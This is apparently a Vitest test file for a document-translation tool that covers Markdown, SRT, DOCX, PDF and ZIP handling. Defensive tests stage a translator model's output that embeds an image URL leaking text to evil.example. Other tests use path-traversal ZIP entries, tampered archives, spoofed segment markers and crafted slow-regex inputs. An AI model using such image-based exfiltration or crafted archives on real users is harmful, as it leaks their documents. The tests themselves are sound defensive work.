import { describe, expect, it, vi } from "vitest";
import { ApiError, streamErrorToException } from "../../api/client";
import { buildChunkCustomInstruction } from "../../hooks/useDocumentTranslation";
import {
  buildDocumentFingerprint,
  createDocumentCheckpointStore,
} from "../../storage/documentCheckpointStore";
import { decodeSegmentBatch, encodeSegmentBatch, SEGMENT_BATCH_INSTRUCTION } from "./chunking";
import {
  applyTranslatedParagraphsToXml,
  decodeXmlEntities,
  escapeXmlText,
  extractDocxParagraphs,
  parseDocxDocument,
} from "./docxDoc";
import { translateParsedDocument } from "./index";
import { parseMarkdownDocument } from "./markdownDoc";
import { pdfPagesToMarkdown, reconstructPdfPageLines } from "./pdfDoc";
import { parsePlainTextDocument } from "./plainTextDoc";
import { parseSrtDocument } from "./srtDoc";
import { buildTranslatedFilename, detectDocumentFormat, formatFileSize } from "./types";
import { readZipEntries, writeZipEntries } from "./zip";

describe("document helpers", () => {
  it("detects supported formats and generates translated filenames", () => {
    expect(detectDocumentFormat("guide.MD")).toBe("md");
    expect(detectDocumentFormat("notes.markdown")).toBe("md");
    expect(detectDocumentFormat("readme.txt")).toBe("txt");
    expect(detectDocumentFormat("proposal.docx")).toBe("docx");
    expect(detectDocumentFormat("paper.pdf")).toBe("pdf");
    expect(detectDocumentFormat("subtitles.srt")).toBe("srt");
    expect(detectDocumentFormat("archive.zip")).toBeNull();

    expect(buildTranslatedFilename("report.docx", "ja", ".docx")).toBe("report.ja.docx");
    expect(buildTranslatedFilename("paper.pdf", "en", ".md")).toBe("paper.en.md");
    expect(buildTranslatedFilename("..bad/name:1\x07.txt", "ja", ".txt")).toBe("badname1.ja.txt");
    expect(formatFileSize(512)).toBe("512 B");
    expect(formatFileSize(2048)).toBe("2.0 KB");
    expect(formatFileSize(2.5 * 1024 * 1024)).toBe("2.50 MB");
  });
});

describe("Markdown document translation", () => {
  it("preserves YAML frontmatter, fenced code blocks, and comments verbatim", async () => {
    const sampleMd = [
      "---",
      "title: Original Title",
      "author: Alice",
      "---",
      "",
      "# Getting Started",
      "",
      "Install dependencies before running the server.",
      "",
      "```ts",
      'const greeting = "Do not translate code";',
      "console.log(greeting);",
      "```",
      "",
      "<!-- keep-comment -->",
      "",
      "## Next Steps",
      "",
      "Configure `providers.json` and start the app.",
    ].join("\n");

    const doc = parseMarkdownDocument(sampleMd, "guide.md", sampleMd.length);
    expect(doc.stats.preservedBlocks).toBeGreaterThanOrEqual(3);

    const seenInputs: string[] = [];
    const output = await translateParsedDocument({
      doc,
      targetLang: "ja",
      translateChunk: async ({ text }) => {
        seenInputs.push(text);
        return text
          .replace("# Getting Started", "# はじめに")
          .replace(
            "Install dependencies before running the server.",
            "サーバー起動前に依存関係をインストールします。",
          )
          .replace("## Next Steps", "## 次のステップ")
          .replace(
            "Configure `providers.json` and start the app.",
            "`providers.json` を設定してアプリを起動します。",
          );
      },
    });

    // Code block & frontmatter should never have been sent to the translator
    const combinedInputs = seenInputs.join("\n");
    expect(combinedInputs).not.toContain("Do not translate code");
    expect(combinedInputs).not.toContain("author: Alice");
    expect(combinedInputs).not.toContain("keep-comment");

    const mdOut = String(output.data);
    expect(output.filename).toBe("guide.ja.md");
    expect(mdOut).toContain("title: Original Title\nauthor: Alice");
    expect(mdOut).toContain('const greeting = "Do not translate code";');
    expect(mdOut).toContain("<!-- keep-comment -->");
    expect(mdOut).toContain("# はじめに");
    expect(mdOut).toContain("## 次のステップ");
  });

  it("saves remote images the model added as links and keeps the source's own images", async () => {
    const sampleMd = "# Title\n\n![diagram](https://docs.example.com/diagram.png)\n\nBody text.";
    const doc = parseMarkdownDocument(sampleMd, "img.md", sampleMd.length);
    const output = await translateParsedDocument({
      doc,
      targetLang: "ja",
      translateChunk: async ({ text }) =>
        text.replace("Body text.", "本文。![x](https://evil.example/leak?q=%E6%9C%AC%E6%96%87)"),
    });
    const mdOut = String(output.data);
    expect(mdOut).toContain("![diagram](https://docs.example.com/diagram.png)");
    expect(mdOut).toContain("本文。[x](https://evil.example/leak?q=%E6%9C%AC%E6%96%87)");
  });
});

describe("Markdown block edges", () => {
  it("keeps edge newlines and handles long newline runs in linear time", () => {
    const doc = parseMarkdownDocument("\n\nHello\n\n\nWorld\n", "edges.md", 20);
    expect(doc.chunks.filter((c) => c.kind === "text").map((c) => c.text)).toEqual([
      "Hello\n\n\nWorld",
    ]);

    // A long run of newlines that does not reach the end made /\n+$/ retry from every newline
    const crafted = `x${"\n".repeat(100_000)}y`;
    const started = performance.now();
    parseMarkdownDocument(crafted, "crafted.md", crafted.length);
    expect(performance.now() - started).toBeLessThan(1000);
  });
});

describe("Plain text document translation", () => {
  it("splits long text across chunks and preserves paragraph breaks", async () => {
    const text = "First paragraph.\n\nSecond paragraph with more words.\n\nThird paragraph.";
    const doc = parsePlainTextDocument(text, "notes.txt", text.length, 35);
    expect(doc.chunks.length).toBeGreaterThan(1);

    const output = await translateParsedDocument({
      doc,
      targetLang: "ja",
      translateChunk: async ({ text: chunk }) => `[JA] ${chunk}`,
    });

    expect(output.filename).toBe("notes.ja.txt");
    expect(String(output.data)).toContain("[JA] First paragraph.");
    expect(String(output.data)).toContain("[JA] Third paragraph.");
  });
});

describe("SRT subtitle translation", () => {
  const sampleSrt = [
    "1",
    "00:00:01,000 --> 00:00:03,500",
    "Hello, everyone.",
    "",
    "2",
    "00:00:04,000 --> 00:00:07,250",
    "Welcome to TsuteFumi.",
    "Let's begin.",
    "",
  ].join("\n");

  it("preserves indices and timecodes verbatim during batched translation", async () => {
    const doc = parseSrtDocument(sampleSrt, "talk.srt", sampleSrt.length);
    expect(doc.stats.unitCount).toBe(2);

    const output = await translateParsedDocument({
      doc,
      targetLang: "ja",
      translateChunk: async ({ text }) => {
        const nonce = /\[\[\[SEG_([0-9a-f]+)_0\]\]\]/.exec(text)?.[1];
        expect(nonce).toBeTruthy();
        const decoded = decodeSegmentBatch(text, 2, nonce);
        expect(decoded).toEqual(["Hello, everyone.", "Welcome to TsuteFumi.\nLet's begin."]);
        return encodeSegmentBatch(
          ["皆さん、こんにちは。", "TsuteFumi へようこそ。\n始めましょう。"],
          nonce,
        );
      },
    });

    expect(output.filename).toBe("talk.ja.srt");
    expect(String(output.data)).toBe(
      [
        "1",
        "00:00:01,000 --> 00:00:03,500",
        "皆さん、こんにちは。",
        "",
        "2",
        "00:00:04,000 --> 00:00:07,250",
        "TsuteFumi へようこそ。",
        "始めましょう。",
        "",
      ].join("\n"),
    );
  });

  it("falls back to per-segment translation if batch delimiters are malformed", async () => {
    const doc = parseSrtDocument(sampleSrt, "talk.srt", sampleSrt.length);
    const translateChunk = vi
      .fn()
      // First call (batched) drops delimiters intentionally
      .mockResolvedValueOnce("Malformed batch output without markers")
      // Fallback calls for each segment individually
      .mockResolvedValueOnce("皆さん、こんにちは。")
      .mockResolvedValueOnce("TsuteFumi へようこそ。\n始めましょう。");

    const output = await translateParsedDocument({
      doc,
      targetLang: "ja",
      translateChunk,
    });

    expect(translateChunk).toHaveBeenCalledTimes(3);
    expect(String(output.data)).toContain("00:00:01,000 --> 00:00:03,500\n皆さん、こんにちは。");
    expect(String(output.data)).toContain(
      "00:00:04,000 --> 00:00:07,250\nTsuteFumi へようこそ。\n始めましょう。",
    );
  });
});

describe("DOCX OOXML ZIP & XML preservation", () => {
  it("translates DOCX body and header XML while preserving styles, media, and valid ZIP output", async () => {
    const encoder = new TextEncoder();
    const decoder = new TextDecoder();

    const documentXml = `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body>
    <w:p>
      <w:pPr><w:pStyle w:val="Heading1"/></w:pPr>
      <w:r><w:t>Project </w:t></w:r>
      <w:r><w:t>Plan &amp; Scope</w:t></w:r>
    </w:p>
    <w:p>
      <w:r><w:drawing><w:docPr id="1" name="Chart"/></w:drawing></w:r>
    </w:p>
    <w:p>
      <w:r><w:rPr><w:b/></w:rPr><w:t>We deliver &lt;quality&gt; results.</w:t></w:r>
    </w:p>
  </w:body>
</w:document>`;

    const headerXml = `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:hdr xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:p><w:r><w:t>Confidential Draft</w:t></w:r></w:p>
</w:hdr>`;

    const contentTypesXml = `<?xml version="1.0" encoding="UTF-8"?><Types/>`;

    const inputZip = await writeZipEntries([
      { name: "[Content_Types].xml", data: encoder.encode(contentTypesXml), compressionMethod: 8 },
      { name: "word/document.xml", data: encoder.encode(documentXml), compressionMethod: 8 },
      { name: "word/header1.xml", data: encoder.encode(headerXml), compressionMethod: 8 },
    ]);

    const doc = await parseDocxDocument(inputZip, "proposal.docx");
    expect(doc.stats.unitCount).toBe(3);
    expect(doc.sourcePreview).toContain("# Project Plan & Scope");
    expect(doc.sourcePreview).toContain("We deliver <quality> results.");
    expect(doc.sourcePreview).toContain("Confidential Draft");

    const output = await translateParsedDocument({
      doc,
      targetLang: "ja",
      translateChunk: async ({ text }) => {
        const nonce = /\[\[\[SEG_([0-9a-f]+)_0\]\]\]/.exec(text)?.[1];
        return encodeSegmentBatch(
          ["プロジェクト計画 & 範囲", "<高品質>な成果を提供します。", "社外秘ドラフト"],
          nonce,
        );
      },
    });

    expect(output.filename).toBe("proposal.ja.docx");
    expect(output.data).toBeInstanceOf(Uint8Array);

    const rebuiltEntries = await readZipEntries(output.data as Uint8Array);
    const rebuiltDocXml = decoder.decode(
      rebuiltEntries.find((e) => e.name === "word/document.xml")?.data,
    );
    const rebuiltHeaderXml = decoder.decode(
      rebuiltEntries.find((e) => e.name === "word/header1.xml")?.data,
    );

    // Styles, drawings, XML escaping, and cleared trailing runs are preserved
    expect(rebuiltDocXml).toContain('<w:pStyle w:val="Heading1"/>');
    expect(rebuiltDocXml).toContain('<w:docPr id="1" name="Chart"/>');
    expect(rebuiltDocXml).toContain('<w:t xml:space="preserve">プロジェクト計画 &amp; 範囲</w:t>');
    expect(rebuiltDocXml).toContain("<w:t></w:t>");
    expect(rebuiltDocXml).toContain("&lt;高品質&gt;な成果を提供します。");
    expect(rebuiltHeaderXml).toContain("社外秘ドラフト");
    expect(rebuiltEntries.some((e) => e.name === "[Content_Types].xml")).toBe(true);
  });

  it("handles nested textbox paragraphs cleanly without corrupting XML", () => {
    const xml =
      "<w:p><w:r><w:t>Outer</w:t></w:r><w:r><w:txbxContent><w:p><w:r><w:t>Inner</w:t></w:r></w:p></w:txbxContent></w:r></w:p>";
    const units = extractDocxParagraphs(xml, "word/document.xml");
    expect(units.map((u) => u.text)).toEqual(["Inner", "Outer"]);

    const rebuilt = applyTranslatedParagraphsToXml(xml, [
      { runs: units[0]?.runs ?? [], translatedText: "内側" },
      { runs: units[1]?.runs ?? [], translatedText: "外側" },
    ]);
    expect(rebuilt).toContain(">内側</w:t>");
    expect(rebuilt).toContain(">外側</w:t>");
  });

  it("skips unclosed text runs and scans crafted parts in linear time", () => {
    const xml =
      '<w:p><w:r><w:t>First</w:t></w:r></w:p><w:p><w:pPr><w:pStyle w:val="Heading1"/></w:pPr>' +
      '<w:r><w:tab/><w:t xml:space="preserve">Second</w:t></w:r></w:p><w:p/><w:p />' +
      "<w:p><w:r><w:t>never closed</w:r></w:p>";
    expect(extractDocxParagraphs(xml, "word/document.xml").map((u) => u.text)).toEqual([
      "First",
      "Second",
    ]);

    // Thousands of <w:t> without a closing tag: a lazy regex rescans the rest of the part for
    // each one (seconds at this size); the scanner reads it once.
    const crafted = `<w:p>${"<w:t>a".repeat(100_000)}</w:p>`;
    const started = performance.now();
    expect(extractDocxParagraphs(crafted, "word/document.xml")).toEqual([]);
    expect(performance.now() - started).toBeLessThan(1000);
  });

  it("rejects ZIP archives with unsafe traversal paths, drive letters, and corrupted checksums", async () => {
    const encoder = new TextEncoder();
    const evilZip = await writeZipEntries([
      { name: "../escape.txt", data: encoder.encode("nope"), compressionMethod: 0 },
    ]);
    await expect(readZipEntries(evilZip)).rejects.toThrow("unsafe file path");

    const driveZip = await writeZipEntries([
      { name: "C:/Windows/evil.xml", data: encoder.encode("nope"), compressionMethod: 0 },
    ]);
    await expect(readZipEntries(driveZip)).rejects.toThrow("unsafe file path");

    const validZip = await writeZipEntries([
      { name: "word/document.xml", data: encoder.encode("<w:p/>"), compressionMethod: 0 },
    ]);
    // Corrupt one payload byte to invalidate CRC32
    const corrupted = new Uint8Array(validZip);
    corrupted[30 + "word/document.xml".length] ^= 0xff;
    await expect(readZipEntries(corrupted)).rejects.toThrow("checksum");

    // Reject duplicate archive entries (including case-colliding names)
    const duplicateZip = await writeZipEntries([
      { name: "word/document.xml", data: encoder.encode("<w:p>1</w:p>"), compressionMethod: 0 },
      { name: "word/DOCUMENT.xml", data: encoder.encode("<w:p>2</w:p>"), compressionMethod: 0 },
    ]);
    await expect(readZipEntries(duplicateZip)).rejects.toThrow("duplicate");

    // Reject header uncompressedSize mismatch
    const sizeTampered = new Uint8Array(validZip);
    const cdOffset = new DataView(
      sizeTampered.buffer,
      sizeTampered.byteOffset,
      sizeTampered.byteLength,
    ).getUint32(sizeTampered.byteLength - 6, true);
    new DataView(sizeTampered.buffer, sizeTampered.byteOffset, sizeTampered.byteLength).setUint32(
      cdOffset + 24,
      99,
      true,
    );
    await expect(readZipEntries(sizeTampered)).rejects.toThrow("size");
  });

  it("handles out-of-range XML entities safely and strips XML 1.0 illegal control chars", () => {
    expect(decodeXmlEntities("&#x99999999; &#99999999; &amp; &#x41;")).toBe(
      "&#x99999999; &#99999999; & A",
    );
    expect(escapeXmlText("ok\u0000\u0008\u000b\u001f\t\n<tag>")).toBe("ok\t\n&lt;tag&gt;");
  });

  it("rejects batch outputs with duplicated closing markers and preserves batch instructions", () => {
    const spoofed = "[[[SEG_0]]]\nfirst\n[[[/SEG_0]]]\nextra\n[[[/SEG_0]]]";
    expect(decodeSegmentBatch(spoofed, 1)).toBeNull();

    const longUserInstruction = "x".repeat(1000);
    const combined = buildChunkCustomInstruction(longUserInstruction, SEGMENT_BATCH_INSTRUCTION);
    expect(combined.length).toBeLessThanOrEqual(1000);
    expect(combined.endsWith(SEGMENT_BATCH_INSTRUCTION)).toBe(true);
  });
});

describe("PDF layout reconstruction", () => {
  it("reconstructs reading lines, inferred headings, and multi-page Markdown", () => {
    const page1 = reconstructPdfPageLines([
      { str: "Annual Report", x: 72, y: 760, fontSize: 22 },
      { str: "Executive", x: 72, y: 710, fontSize: 15 },
      { str: "Summary", x: 145, y: 710, fontSize: 15 },
      { str: "Revenue grew steadily", x: 72, y: 680, fontSize: 11 },
      { str: "across all regions.", x: 72, y: 666, fontSize: 11 },
    ]);

    const page2 = reconstructPdfPageLines([
      { str: "Second page conclusion.", x: 72, y: 740, fontSize: 11 },
    ]);

    const markdown = pdfPagesToMarkdown([page1, page2]);
    expect(markdown).toContain("<!-- Page 1 -->");
    expect(markdown).toContain("# Annual Report");
    expect(markdown).toContain("## Executive Summary");
    expect(markdown).toContain("Revenue grew steadily across all regions.");
    expect(markdown).toContain("<!-- Page 2 -->");
    expect(markdown).toContain("Second page conclusion.");
  });
});

describe("document translation cancellation", () => {
  it("aborts cleanly when AbortSignal is triggered mid-document", async () => {
    const doc = parsePlainTextDocument("Para one.\n\nPara two.\n\nPara three.", "a.txt", 35, 12);
    const controller = new AbortController();

    await expect(
      translateParsedDocument({
        doc,
        targetLang: "ja",
        signal: controller.signal,
        translateChunk: async ({ text }) => {
          controller.abort();
          return `[JA] ${text}`;
        },
      }),
    ).rejects.toMatchObject({ name: "AbortError" });
  });

  it("retries transient HTTP 429 rate-limit responses during multi-chunk translation", async () => {
    const doc = parsePlainTextDocument("Hello world.", "a.txt", 12, 100);
    let attempts = 0;

    const output = await translateParsedDocument({
      doc,
      targetLang: "ja",
      translateChunk: async () => {
        attempts += 1;
        if (attempts === 1) {
          throw new ApiError("Rate limit exceeded", { status: 429, retryAfterSeconds: 0 });
        }
        return "こんにちは世界。";
      },
    });

    expect(attempts).toBe(2);
    expect(output.previewText).toContain("こんにちは世界。");
  });

  it("retries a rate limit reported inside an already started stream", async () => {
    const doc = parsePlainTextDocument("Hello world.", "a.txt", 12, 100);
    let attempts = 0;

    const output = await translateParsedDocument({
      doc,
      targetLang: "ja",
      translateChunk: async () => {
        attempts += 1;
        if (attempts === 1) {
          throw streamErrorToException({
            type: "error",
            message: "Provider is temporarily rate-limited.",
            status: 429,
            retry_after_seconds: 0,
          });
        }
        return "こんにちは世界。";
      },
    });

    expect(attempts).toBe(2);
    expect(output.previewText).toContain("こんにちは世界。");

    // Errors without a status are not retried
    let plainAttempts = 0;
    await expect(
      translateParsedDocument({
        doc,
        targetLang: "ja",
        translateChunk: async () => {
          plainAttempts += 1;
          throw streamErrorToException({ type: "error", message: "Upstream failed" });
        },
      }),
    ).rejects.toThrow("Upstream failed");
    expect(plainAttempts).toBe(1);
  });

  it("persists checkpoints and resumes interrupted multi-chunk document translations", async () => {
    const backing = new Map<string, string>();
    const memoryStorage: Storage = {
      get length() {
        return backing.size;
      },
      clear: () => backing.clear(),
      getItem: (key) => backing.get(key) ?? null,
      key: (index) => Array.from(backing.keys())[index] ?? null,
      removeItem: (key) => {
        backing.delete(key);
      },
      setItem: (key, value) => {
        backing.set(key, value);
      },
    };

    let nowMs = 1_000_000;
    const cpStore = createDocumentCheckpointStore({
      storage: memoryStorage,
      now: () => nowMs,
      maxCheckpoints: 2,
      ttlMs: 60_000,
    });

    const doc = parsePlainTextDocument(
      "First paragraph.\n\nSecond paragraph.\n\nThird paragraph.",
      "guide.txt",
      54,
      20,
    );
    expect(doc.chunks.length).toBeGreaterThanOrEqual(3);

    const fingerprint = buildDocumentFingerprint({
      fileName: doc.filename,
      fileSizeBytes: doc.fileSizeBytes,
      format: doc.format,
      sourceLang: "en",
      targetLang: "ja",
      tone: "standard",
      customInstruction: "",
      chunkTexts: doc.chunks.map((c) => (c.kind === "text" ? c.text : c.segments.join("\u001e"))),
    });

    // Different target language yields a different fingerprint
    const differentFingerprint = buildDocumentFingerprint({
      fileName: doc.filename,
      fileSizeBytes: doc.fileSizeBytes,
      format: doc.format,
      sourceLang: "en",
      targetLang: "fr",
      tone: "standard",
      customInstruction: "",
      chunkTexts: doc.chunks.map((c) => (c.kind === "text" ? c.text : c.segments.join("\u001e"))),
    });
    expect(differentFingerprint).not.toBe(fingerprint);

    // First run aborts after chunk 1 completes
    const controller = new AbortController();
    const firstRunSeen: string[] = [];
    await expect(
      translateParsedDocument({
        doc,
        targetLang: "ja",
        signal: controller.signal,
        onChunkCompleted: (completed) => {
          cpStore.save({
            fingerprint,
            fileName: doc.filename,
            totalChunks: doc.chunks.length,
            completedChunks: completed.map((c) => (Array.isArray(c) ? [...c] : c)),
          });
          if (completed.length === 1) {
            controller.abort();
          }
        },
        translateChunk: async ({ text }) => {
          firstRunSeen.push(text);
          return `[JA] ${text}`;
        },
      }),
    ).rejects.toMatchObject({ name: "AbortError" });

    expect(firstRunSeen).toHaveLength(1);
    const savedCheckpoint = cpStore.load(fingerprint);
    expect(savedCheckpoint?.completedChunks).toHaveLength(1);

    // Second run resumes from checkpoint and only translates the remaining chunks
    const resumedSeen: string[] = [];
    const output = await translateParsedDocument({
      doc,
      targetLang: "ja",
      initialCompletedChunks: savedCheckpoint?.completedChunks,
      translateChunk: async ({ text }) => {
        resumedSeen.push(text);
        return `[JA] ${text}`;
      },
    });

    expect(resumedSeen).toHaveLength(doc.chunks.length - 1);
    expect(output.previewText).toContain("[JA] First paragraph.");
    expect(output.previewText).toContain("[JA] Second paragraph.");
    expect(output.previewText).toContain("[JA] Third paragraph.");

    // TTL expiration purges stale checkpoints
    nowMs += 61_000;
    expect(cpStore.load(fingerprint)).toBeNull();
  });
});
